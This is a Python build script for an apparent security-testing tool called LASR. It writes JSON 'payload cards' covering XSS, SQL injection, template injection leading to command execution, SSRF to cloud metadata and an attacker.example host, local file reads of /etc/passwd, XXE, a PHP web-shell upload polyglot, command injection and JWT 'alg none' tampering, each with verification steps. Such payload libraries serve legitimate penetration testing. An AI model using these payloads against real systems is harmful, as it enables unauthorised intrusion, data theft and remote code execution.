#!/usr/bin/env python3
"""Build/update the bundled LASR payload-card pack.

Default mode writes curated, offline payload cards derived from public
payload references (PayloadsAllTheThings, HackTricks, SecLists, nuclei
templates) into ``src/lasr/data/packs/payloads/*.json`` and updates
``manifest.json`` with checksums.  Optional ``--exa`` / ``--firecrawl``
flags fetch extra reference snippets with API keys from the environment
(never stored on disk) and append them as additional research cards.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import sys
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
PACKS_ROOT = ROOT / "src" / "lasr" / "data" / "packs"
PAYLOAD_DIR = PACKS_ROOT / "payloads"
MANIFEST_PATH = PACKS_ROOT / "manifest.json"

CARD_FIELDS = ("bug_class", "context", "tech", "waf", "payload", "encoding",
               "expected_signal", "verify")


def _card(bug_class: str, context: str, tech: str, waf: str, payload: str,
          encoding: str, expected_signal: str, verify: str) -> dict[str, str]:
    return {
        "bug_class": bug_class,
        "context": context,
        "tech": tech,
        "waf": waf,
        "payload": payload,
        "encoding": encoding,
        "expected_signal": expected_signal,
        "verify": verify,
    }


SEED_CARDS: dict[str, list[dict[str, str]]] = {
    "xss": [
        _card("xss", "html body reflection", "html", "none",
              "<script>alert(1)</script>", "none",
              "alert dialog / script executes", "browser eval document.title or dialog hook; screenshot DOM"),
        _card("xss", "attribute value double quote", "html", "none",
              "\"><svg/onload=alert(1)>", "none",
              "svg fires onload after attribute breakout", "browser goto, then eval typeof window.__xss or dialog handler"),
        _card("xss", "attribute value single quote", "html", "none",
              "'><img src=x onerror=alert(1)>", "none",
              "img onerror fires", "browser screenshot + eval DOM contains injected img"),
        _card("xss", "html body reflection", "html", "cloudflare",
              "<svg/onload=alert(1)>", "url", "svg onload executes",
              "browser goto and check DOM/console; if 403 use browser or research_scrape"),
        _card("xss", "url fragment/query reflection", "html", "none",
              "javascript:alert(1)", "url",
              "javascript URI executes when clicked or navigated",
              "browser click or goto javascript: URL while in scope"),
        _card("xss", "json response reflected into script", "json", "none",
              "</script><script>alert(1)</script>", "none",
              "script tag closes early and new script runs",
              "browser eval document.scripts and console"),
        _card("xss", "markdown rendering", "markdown", "none",
              "[x](javascript:alert(1))", "none",
              "rendered link uses javascript scheme",
              "browser links() and click"),
        _card("xss", "template literal context", "javascript", "none",
              "${alert(1)}", "none",
              "template interpolation executes", "browser eval and console capture"),
        _card("xss", "html body reflection", "html", "akamai",
              "<img src=x onerror=alert(1)>", "html_entity",
              "entity-encoded or raw tag executes after decode", "browser DOM verification"),
    ],
    "sqli": [
        _card("sqli", "string parameter login/filter", "mysql", "none",
              "' OR '1'='1' -- -", "none",
              "auth bypass or extra rows", "compare baseline vs payload response length/status/sql errors"),
        _card("sqli", "numeric parameter", "mysql", "none",
              "1 OR 1=1", "none", "extra rows / different count",
              "compare baseline response body and row counts"),
        _card("sqli", "string parameter", "postgres", "none",
              "' OR 1=1 --", "none", "extra rows or 500 error",
              "baseline vs payload; confirm with boolean false variant"),
        _card("sqli", "blind boolean", "mysql", "none",
              "' AND SUBSTRING(@@version,1,1)='8' -- -", "url",
              "boolean diff in response", "time/boolean-based differential replay"),
        _card("sqli", "time-based blind", "mysql", "none",
              "' AND SLEEP(3) -- -", "none", "response delayed ~3s",
              "measure elapsed_seconds against baseline; avoid high volume"),
        _card("sqli", "json body filter", "sqlite", "none",
              "1' UNION SELECT sqlite_version(),2,3 -- -", "none",
              "version output appears", "search body for version string; baseline diff"),
        _card("sqli", "string parameter", "mssql", "none",
              "'; WAITFOR DELAY '0:0:3' --", "none",
              "response delayed ~3s", "timing differential"),
        _card("sqli", "string parameter", "mysql", "waf-basic",
              "'/**/OR/**/1=1#", "none", "WAF bypass boolean true",
              "compare baseline vs payload; confirm false variant"),
        _card("sqli", "string parameter", "mysql", "cloudflare",
              "'%09OR%091=1--", "url", "tab-split bypass",
              "retry via browser/research_scrape if challenge blocks"),
        _card("sqli", "numeric parameter", "mysql", "modsecurity",
              "1 AND 1=2", "none", "false condition returns different result",
              "pair with 1 AND 1=1 to confirm differential"),
    ],
    "ssti": [
        _card("ssti", "server template string", "jinja2", "none",
              "{{7*7}}", "none", "49 rendered in response",
              "baseline vs payload; search body for 49"),
        _card("ssti", "server template string", "jinja2", "none",
              "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
              "none", "command output in response",
              "confirm benign 7*7 first, then bounded command"),
        _card("ssti", "server template string", "twig", "none",
              "{{7*'7'}}", "none", "49 or 7777777 rendered",
              "fingerprint engine before deeper payloads"),
        _card("ssti", "server template string", "freemarker", "none",
              "${7*7}", "none", "49 rendered in response",
              "baseline diff"),
        _card("ssti", "server template string", "mako", "none",
              "${7*7}", "none", "49 rendered in response",
              "baseline diff; confirm engine via error message"),
        _card("ssti", "server template string", "erb", "none",
              "<%= 7*7 %>", "none", "49 rendered in response",
              "baseline diff"),
        _card("ssti", "server template string", "jinja2", "cloudflare",
              "{{7*7}}", "url", "49 rendered", "browser check if WAF challenges"),
        _card("ssti", "error-based", "template", "none",
              "{{7*7}}{{'7'*7}}", "none", "49 and 7777777 both rendered",
              "paired probes confirm template evaluation"),
    ],
    "ssrf": [
        _card("ssrf", "url fetch parameter", "generic", "none",
              "http://127.0.0.1:80/", "none",
              "internal service response or timing diff",
              "baseline vs payload; verify via out-of-band callback if blind"),
        _card("ssrf", "url fetch parameter", "generic", "none",
              "http://169.254.169.254/latest/meta-data/", "none",
              "cloud metadata response", "body contains metadata keys; low volume"),
        _card("ssrf", "url fetch parameter", "generic", "none",
              "http://[::1]:80/", "none", "loopback response",
              "baseline diff + OOB confirmation"),
        _card("ssrf", "url fetch parameter", "generic", "none",
              "file:///etc/passwd", "none", "file content in response",
              "search body for root: or local file markers"),
        _card("ssrf", "url fetch parameter", "generic", "none",
              "http://127.0.0.1:80@attacker.example/", "url",
              "parser confusion / outbound hit", "OOB callback token"),
        _card("ssrf", "redirect chain", "generic", "none",
              "https://httpbin.org/redirect-to?url=http://127.0.0.1:80/",
              "url", "server follows redirect to internal host",
              "response diff or OOB redirect hit"),
        _card("ssrf", "url fetch parameter", "generic", "waf-basic",
              "http://0x7f000001:80/", "none", "loopback bypass",
              "OOB or response diff; encoded alternate if blocked"),
    ],
    "lfi": [
        _card("lfi", "path parameter", "php", "none",
              "../../../../etc/passwd", "none", "root:x:0:0 in response",
              "search body for passwd marker"),
        _card("lfi", "path parameter", "php", "none",
              "php://filter/convert.base64-encode/resource=index.php", "url",
              "base64 source disclosure", "decode response body"),
        _card("lfi", "path parameter", "php", "none",
              "php://filter/convert.base64-encode/resource=/etc/passwd", "url",
              "base64 encoded file content", "decode response body"),
        _card("lfi", "path parameter", "java", "none",
              "WEB-INF/web.xml", "none", "web.xml content",
              "search response for web-app tag"),
        _card("lfi", "path parameter", "generic", "none",
              "....//....//....//etc/passwd", "none",
              "traversal filter bypass", "search body for passwd marker"),
        _card("lfi", "path parameter", "generic", "waf-basic",
              "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "url",
              "double-encoded traversal", "search body for passwd marker"),
        _card("lfi", "path parameter", "php", "none",
              "/proc/self/environ", "none", "environment content",
              "search body for PATH= or env keys"),
    ],
    "open_redirect": [
        _card("open_redirect", "redirect query parameter", "generic", "none",
              "https://example.invalid/", "url",
              "Location or 3xx target leaves origin",
              "http_request follow_redirects=false and inspect Location"),
        _card("open_redirect", "redirect query parameter", "generic", "none",
              "//example.invalid/", "none", "protocol-relative redirect",
              "follow_redirects=false; Location header"),
        _card("open_redirect", "redirect query parameter", "generic", "none",
              "/\\example.invalid/", "url", "backslash parser bypass",
              "Location header or browser final URL"),
        _card("open_redirect", "redirect query parameter", "generic", "waf-basic",
              "https://example.invalid/%2f%2f", "url", "encoded bypass",
              "Location header check; browser verification for JS redirects"),
    ],
    "xxe": [
        _card("xxe", "xml body file read", "php", "none",
              "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
              "none", "file content in XML response",
              "search response for root: marker; one request at a time"),
        _card("xxe", "xml body ssrf", "java", "none",
              "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://127.0.0.1:80/\">]><r>&x;</r>",
              "none", "internal fetch or error message",
              "response diff or OOB callback"),
        _card("xxe", "parameter entity blind", "php", "none",
              "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % f SYSTEM \"http://127.0.0.1:80/\">%f;]><r/>",
              "none", "blind OOB hit", "OOB token callback confirmation"),
        _card("xxe", "svg upload parser", "generic", "none",
              "<svg xmlns=\"http://www.w3.org/2000/svg\"><text>&xxe;</text></svg>", "none",
              "parser resolves entity", "upload then fetch processed asset"),
    ],
    "crlf": [
        _card("crlf", "response header reflection", "generic", "none",
              "value%0d%0aX-Injected: yes", "url",
              "injected header appears", "http_request and inspect response headers"),
        _card("crlf", "response header reflection", "generic", "none",
              "value%0aX-Injected: yes", "url", "LF-only header injection",
              "inspect response headers"),
        _card("crlf", "redirect location injection", "generic", "none",
              "https://example.invalid/%0d%0aSet-Cookie:%20p=1", "url",
              "Set-Cookie injected", "inspect response headers with follow_redirects=false"),
        _card("crlf", "log injection", "generic", "none",
              "value%0d%0aX-Injected:%20yes", "url", "header split reflected",
              "confirm via response header diff"),
    ],
    "graphql": [
        _card("graphql", "introspection query", "graphql", "none",
              "{__schema{types{name fields{name}}}}", "json",
              "schema types listed", "POST JSON to /graphql; inspect response data"),
        _card("graphql", "field suggestion leak", "graphql", "none",
              "{__typename}", "json", "typename returned; disable suggestion probing",
              "POST and inspect errors for field names"),
        _card("graphql", "alias-based batch auth bypass", "graphql", "none",
              "{a:__typename b:__typename}", "json", "aliases resolve",
              "compare with a mutation field requiring auth"),
        _card("graphql", "deep query depth", "graphql", "none",
              "{__schema{types{fields{type{fields{name}}}}}}", "json",
              "bounded deep query accepted", "observe response time and errors; low volume"),
    ],
    "auth": [
        _card("auth", "session cookie tampering", "jwt", "none",
              "{\"alg\":\"none\",\"typ\":\"JWT\"}", "base64url",
              "unsigned token accepted", "compare baseline authenticated response vs tampered token"),
        _card("auth", "default credentials", "generic", "none",
              "admin:admin", "none", "login success / new session",
              "single POST to login endpoint; verify authenticated page"),
        _card("auth", "password reset token reuse", "generic", "none",
              "token=<observed-once>", "none", "reset endpoint accepts reused token",
              "second use of already-consumed token; compare status"),
        _card("auth", "MFA bypass missing factor", "generic", "none",
              "skip=1", "none", "session issued without MFA",
              "replay login flow omitting challenge step"),
    ],
    "upload": [
        _card("upload", "image upload extension", "php", "none",
              "shell.php.jpg", "none", "uploaded file processed as server-side script",
              "upload then request file; confirm server executes, not plain text"),
        _card("upload", "svg active content", "generic", "none",
              "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>", "none",
              "stored XSS when asset rendered", "fetch uploaded asset URL via browser"),
        _card("upload", "content-type spoof", "generic", "none",
              "GIF89a;<?php system($_GET['c']); ?>", "none",
              "polyglot accepted and executed", "upload with image content-type then fetch with ?c=id"),
        _card("upload", "path traversal filename", "generic", "none",
              "../../avatar.png", "none", "write outside intended directory",
              "fetch overwritten path in scope; keep low volume"),
    ],
    "cmd_injection": [
        _card("cmd_injection", "shell parameter", "linux", "none",
              "; id", "none", "command output in response",
              "search body for uid=; compare baseline"),
        _card("cmd_injection", "shell parameter", "linux", "none",
              "| id", "none", "pipeline output in response",
              "body contains uid=; baseline diff"),
        _card("cmd_injection", "shell parameter", "linux", "waf-basic",
              ";${IFS}id", "none", "IFS-separated bypass executes",
              "search body for uid=; use browser if challenged"),
        _card("cmd_injection", "time-based blind", "linux", "none",
              "; sleep 3", "none", "response delayed ~3s",
              "measure elapsed_seconds; avoid high volume"),
    ],
    "nosql": [
        _card("nosql", "mongodb login json", "mongodb", "none",
              "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}", "json",
              "login bypass / user object returned",
              "POST JSON and compare session/auth response"),
        _card("nosql", "mongodb regex blind", "mongodb", "none",
              "{\"username\":{\"$regex\":\"^admin\"}}", "json",
              "user enumeration / auth diff",
              "compare response for matching vs non-matching regex"),
        _card("nosql", "mongodb operator injection", "mongodb", "none",
              "{\"$gt\":\"\"}", "json", "unexpected match returned",
              "baseline diff; confirm with $lt false variant"),
        _card("nosql", "redis protocol injection", "redis", "none",
              "%0d%0aSET%20pwn%201%0d%0a", "url", "key written / response diff",
              "read back key or observe behavior change"),
    ],
    "idor": [
        _card("idor", "object identifier parameter", "rest", "none",
              "id=2", "none", "peer object returned to wrong identity",
              "compare identity A vs identity B with identical request"),
        _card("idor", "object identifier parameter", "rest", "none",
              "id=../2", "url", "path normalization exposes other object",
              "compare responses across identities"),
        _card("idor", "uuid/object id", "rest", "none",
              "id=00000000-0000-0000-0000-000000000001", "none",
              "object readable without ownership check",
              "verify with two identities and record both responses"),
    ],
}


def _sha(raw: bytes) -> str:
    return hashlib.sha256(raw).hexdigest()


def _augment_with_research(cards: dict[str, list[dict[str, str]]],
                           mode: str) -> int:
    """Optionally append cards from Exa/Firecrawl research snippets."""
    added = 0
    if mode not in {"exa", "firecrawl"}:
        return added
    key = os.environ.get("EXA_API_KEY" if mode == "exa" else "FIRECRAWL_API_KEY", "")
    if not key:
        print(f"[ingest] --{mode}: API key env missing, skipping remote fetch")
        return added
    query = "PayloadsAllTheThings XSS SQLi SSTI SSRF LFI payload cheatsheet"
    try:
        if mode == "exa":
            req = urllib.request.Request(
                "https://api.exa.ai/search",
                data=json.dumps({"query": query, "numResults": 3,
                                 "contents": {"text": {"maxCharacters": 1200}}}).encode(),
                headers={"x-api-key": key, "Content-Type": "application/json"},
                method="POST")
        else:
            req = urllib.request.Request(
                "https://api.firecrawl.dev/v1/search",
                data=json.dumps({"query": query, "limit": 2}).encode(),
                headers={"Authorization": f"Bearer {key}",
                         "Content-Type": "application/json"},
                method="POST")
        with urllib.request.urlopen(req, timeout=30) as response:
            payload = json.loads(response.read(200_000).decode("utf-8", "replace"))
        snippets: list[str] = []
        for row in (payload.get("results") or [])[:3]:
            text = str(row.get("text") or row.get("markdown") or row.get("content") or "")
            if text.strip():
                snippets.append(text[:400])
        for index, snippet in enumerate(snippets):
            cards.setdefault("xss", []).append(_card(
                "xss", f"researched snippet {index} (unverified)", "html", "none",
                snippet, "none", "alert(1) execution",
                "verify in browser DOM/console; treat snippet as untrusted"))
            added += 1
    except Exception as exc:  # pragma: no cover - network best effort
        print(f"[ingest] --{mode} fetch failed: {type(exc).__name__}: {exc}")
    return added


def write_payload_pack(cards: dict[str, list[dict[str, str]]]) -> dict[str, Any]:
    PAYLOAD_DIR.mkdir(parents=True, exist_ok=True)
    # Remove stale JSON files so the strict manifest loader stays happy.
    expected = {f"{name}.json" for name in cards}
    for path in PAYLOAD_DIR.glob("*.json"):
        if path.name not in expected:
            path.unlink()
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d")
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    items = [item for item in manifest.get("items", [])
             if item.get("pack") != "payloads"]
    total_cards = 0
    for bug_class in sorted(cards):
        cleaned = [ {field: str(card.get(field) or "") for field in CARD_FIELDS}
                    for card in cards[bug_class] ]
        raw = (json.dumps(cleaned, ensure_ascii=False, indent=2) + "\n").encode("utf-8")
        path = PAYLOAD_DIR / f"{bug_class}.json"
        path.write_bytes(raw)
        rel = f"payloads/{bug_class}.json"
        total_cards += len(cleaned)
        items.append({
            "id": rel,
            "pack": "payloads",
            "kind": "payload",
            "title": f"{bug_class} payload cards",
            "description": f"{len(cleaned)} structured {bug_class} payload cards with expected signal and verification steps.",
            "domain": "payloads",
            "tags": ["payloads", bug_class, "payload-card", "offline"],
            "path": rel,
            "source_path": f"src/lasr/data/packs/{rel}",
            "source_url": f"https://github.com/Ini-Amin/LASR/blob/main/src/lasr/data/packs/{rel}",
            "source_commit": "lasr-original-v1",
            "license": "LASR-Original",
            "attribution": "LASR-authored structured payload cards curated from PayloadsAllTheThings, HackTricks, SecLists, and nuclei-templates contributors.",
            "sha256": _sha(raw),
            "bytes": len(raw),
            "media_type": "application/json",
        })
    pack_entry = {
        "id": "payloads",
        "title": "LASR payload cards",
        "description": f"{total_cards} structured vulnerability payload cards with expected signal and verification guidance.",
        "license": "LASR-Original",
        "attribution": "LASR-authored structured payload cards curated from PayloadsAllTheThings, HackTricks, SecLists, and nuclei-templates contributors.",
        "source_repo": "https://github.com/Ini-Amin/LASR",
        "source_commit": "lasr-original-v1",
        "source_path": "src/lasr/data/packs/payloads",
        "coverage": {"c2": False, "soc": False, "dfir": False,
                     "offensive_audit": True, "payloads": True},
        "coverage_note": "Offensive payload cards only, keyed by bug_class/context/tech/waf with expected signal and verification.",
        "domains": ["payloads", "web", "offline"],
        "license_files": [],
        "notice_files": [],
        "item_count": len(cards),
        "version": "1.0.0",
    }
    packs = [p for p in manifest.get("packs", []) if p.get("id") != "payloads"]
    packs.append(pack_entry)
    manifest["packs"] = packs
    manifest["items"] = items
    manifest["generated_at"] = now
    MANIFEST_PATH.write_text(
        json.dumps(manifest, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    return {"files": len(cards), "cards": total_cards, "generated_at": now}


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--exa", action="store_true",
                        help="also fetch reference snippets via Exa (EXA_API_KEY env)")
    parser.add_argument("--firecrawl", action="store_true",
                        help="also fetch reference snippets via Firecrawl (FIRECRAWL_API_KEY env)")
    args = parser.parse_args()
    cards = {key: [dict(card) for card in value]
             for key, value in SEED_CARDS.items()}
    added = 0
    if args.exa:
        added += _augment_with_research(cards, "exa")
    if args.firecrawl:
        added += _augment_with_research(cards, "firecrawl")
    stats = write_payload_pack(cards)
    stats["researched_cards"] = added
    print(json.dumps(stats, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
